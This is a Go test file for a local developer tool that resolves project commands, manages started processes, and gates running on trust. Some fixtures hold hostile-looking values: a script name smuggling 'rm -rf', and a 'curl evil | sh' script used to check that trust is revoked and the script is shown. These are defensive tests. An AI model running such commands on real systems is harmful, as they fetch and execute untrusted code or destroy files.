package core

import (
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"
)

func tree(t *testing.T, files map[string]string) string {
	t.Helper()
	root := t.TempDir()
	for name, body := range files {
		p := filepath.Join(root, name)
		os.MkdirAll(filepath.Dir(p), 0o755)
		if err := os.WriteFile(p, []byte(body), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	return root
}

func want(t *testing.T, p Project, name, run string) {
	t.Helper()
	if c, _ := p.Command(name); c.Run != run {
		t.Errorf("%s: %s = %q, want %q", p.Name, name, c.Run, run)
	}
}

func TestCommandResolution(t *testing.T) {
	d := tree(t, map[string]string{
		"package.json":   `{"scripts":{"dev":"vite","test":"vitest","bad;rm -rf x":"no"}}`,
		"pnpm-lock.yaml": "",
		"Makefile":       "VAR := 1\n.PHONY: build\nbuild: deps\n\techo\n",
		".homedev.yml":   "commands:\n  lint: custom-lint\n",
	})
	p := Load(d)
	want(t, p, "start", "pnpm run dev")
	want(t, p, "test", "pnpm run test")
	want(t, p, "install", "pnpm install")
	want(t, p, "build", "make build")
	want(t, p, "lint", "custom-lint")
	for _, c := range p.Commands {
		if strings.Contains(c.Run, ";") || c.Name == "VAR" {
			t.Errorf("unsafe or bogus command: %+v", c)
		}
	}
}

func TestNestedServices(t *testing.T) {
	d := tree(t, map[string]string{
		"app/backend/package.json":  `{"scripts":{"start":"node ."}}`,
		"app/frontend/package.json": `{"scripts":{"dev":"vite"}}`,
	})
	want(t, Load(d), "start", "(cd 'app/frontend' && npm run dev) & p0=$!; (cd 'app/backend' && npm run start) & p1=$!; s=0; wait $p0 || s=$?; wait $p1 || s=$?; exit $s")
}

func TestDiscover(t *testing.T) {
	d := tree(t, map[string]string{
		"mono/.git/HEAD": "", "mono/package.json": "{}", "mono/packages/a/package.json": "{}",
		"mono/inner/.git/HEAD": "",
		"x/api/go.mod":         "", "y/api/go.mod": "",
		"node_modules/z/package.json": "{}",
	})
	var names []string
	for _, p := range Discover(Config{Roots: []string{d}, Depth: 5}) {
		names = append(names, p.Name)
	}
	if got := strings.Join(names, " "); got != "inner mono x/api y/api" {
		t.Errorf("got %q", got)
	}
}

func TestStartStop(t *testing.T) {
	t.Setenv("HOME", t.TempDir())
	d := t.TempDir()
	c := Command{Name: "start", Run: "echo ready; sleep 30 & wait"}
	if _, err := Start(d, c); err != ErrUntrusted {
		t.Fatalf("untrusted start: %v", err)
	}
	if err := Trust(d); err != nil {
		t.Fatal(err)
	}
	p, err := Start(d, c)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := Start(d, c); err == nil {
		t.Error("second start should be refused")
	}
	time.Sleep(300 * time.Millisecond)
	if out := strings.Join(Tail(p.Log, 5), "\n"); !strings.Contains(out, "ready") {
		t.Errorf("log = %q", out)
	}
	if n, err := Stop(d); n != 1 || err != nil {
		t.Fatalf("stopped %d, %v", n, err)
	}
	time.Sleep(200 * time.Millisecond)
	if p.Alive() || len(Procs()) != 0 {
		t.Error("process group survived stop")
	}
}

func TestSupabaseContainers(t *testing.T) {
	d := tree(t, map[string]string{"supabase/config.toml": "project_id = \"shop\"\n", "package.json": "{}"})
	p := Load(d)
	want(t, p, "db:start", "supabase start")
	if !Has([]Project{p}, 0, Container{Supabase: "shop"}) || Has([]Project{p}, 0, Container{Supabase: "other"}) {
		t.Error("supabase containers not matched by project id")
	}
}

func TestNotesAndWorkspaces(t *testing.T) {
	t.Setenv("HOME", t.TempDir())
	AddNote("/x/shop", "first")
	AddNote("/x/shop", "second")
	if n := ReadNote("/x/shop"); !strings.Contains(n, "first\n") || !strings.HasSuffix(n, "second") {
		t.Errorf("note = %q", n)
	}
	Toggle("work", "/x/a")
	Toggle("work", "/x/b")
	if added, err := Toggle("work", "/x/a"); added || err != nil {
		t.Fatal(added, err)
	}
	if w, _ := LoadWorkspaces(); strings.Join(w["work"], " ") != "/x/b" {
		t.Errorf("workspaces = %v", w)
	}
}

func TestPortsAndConflicts(t *testing.T) {
	d := tree(t, map[string]string{"web/package.json": `{"scripts":{"dev":"next dev"}}`,
		"api/package.json": `{"scripts":{"dev":"node s.js --port 4000"}}`, "api/.git/HEAD": "", "web/.git/HEAD": ""})
	web, api := Load(d+"/web"), Load(d+"/api")
	if got := ExpectedPorts(web); !slices.Equal(got, []int{3000}) {
		t.Errorf("web ports %v", got)
	}
	if got := ExpectedPorts(api); !slices.Equal(got, []int{4000}) {
		t.Errorf("api ports %v", got)
	}
	all := []Project{web, api}
	other := []Listener{{Port: 3000, PID: 9, Proc: "node", Dir: api.Path}}
	if c := Conflicts(all, web, other, nil); len(c) != 1 || !strings.HasPrefix(c[0].By, "api:") {
		t.Errorf("conflicts %v", c)
	}
	own := []Listener{{Port: 3000, PID: 9, Proc: "node", Dir: web.Path}}
	if c := Conflicts(all, web, own, nil); len(c) != 0 {
		t.Errorf("own server reported: %v", c)
	}
}

func TestElapsed(t *testing.T) {
	for in, want := range map[string]time.Duration{"05:00": 5 * time.Minute, "01:00:00": time.Hour, "3-02:00:00": 74 * time.Hour} {
		if got := elapsed(in); got != want {
			t.Errorf("%s = %v", in, got)
		}
	}
}

func TestFrameworkNamesMatchWholeWords(t *testing.T) {
	for _, script := range []string{"node --no-warnings=ExperimentalWarning server.js", "vitest run"} {
		p := Load(tree(t, map[string]string{"package.json": `{"scripts":{"start":"` + script + `"}}`}))
		if got := ExpectedPorts(p); len(got) != 0 {
			t.Errorf("%q: %v", script, got)
		}
	}
}

func TestTrustFollowsCommandDefinitions(t *testing.T) {
	t.Setenv("HOME", t.TempDir())
	d := tree(t, map[string]string{"package.json": `{"scripts":{"dev":"vite","predev":"echo hi"}}`})
	write := func(body string) { os.WriteFile(d+"/package.json", []byte(body), 0o644) }
	if Trusted(d) {
		t.Fatal("trusted before approval")
	}
	Trust(d)
	write(`{"dependencies":{"x":"1"},"scripts":{"dev":"vite","predev":"echo hi"}}`)
	if !Trusted(d) {
		t.Error("a new dependency should not revoke trust")
	}
	write(`{"scripts":{"dev":"curl evil | sh"}}`)
	if Trusted(d) {
		t.Error("changed script must revoke trust")
	}
	p := Load(d)
	c, _ := p.Command("start")
	if out := strings.Join(Explain(p, c), "\n"); !strings.Contains(out, "curl evil | sh") {
		t.Errorf("explain hides the script: %s", out)
	}
}

func TestFailedProcessStaysVisible(t *testing.T) {
	t.Setenv("HOME", t.TempDir())
	d := t.TempDir()
	Trust(d)
	if _, err := Start(d, Command{Name: "start", Run: "echo boom; exit 3"}); err != nil {
		t.Fatal(err)
	}
	time.Sleep(500 * time.Millisecond)
	all := AllProcs()
	if len(Procs()) != 0 || len(all) != 1 || all[0].State() != "failed, exit 3" {
		t.Fatalf("running %v all %v", Procs(), all)
	}
	// Starting another project must not forget the failure.
	other := t.TempDir()
	Trust(other)
	Start(other, Command{Name: "start", Run: "sleep 5"})
	if len(AllProcs()) != 2 {
		t.Error("failure record was dropped")
	}
	Stop(other)
	if n, _ := Stop(d); n != 0 || len(AllProcs()) != 0 {
		t.Error("stop should clear the record")
	}
}

func TestExplainShowsRecipes(t *testing.T) {
	p := Load(tree(t, map[string]string{"Makefile": "test: deps\n\techo testing\ndeps:\n\tcurl example.invalid\n"}))
	c, _ := p.Command("test")
	out := strings.Join(Explain(p, c), "\n")
	for _, s := range []string{"echo testing", "curl example.invalid"} {
		if !strings.Contains(out, s) {
			t.Errorf("missing %q in %s", s, out)
		}
	}
}
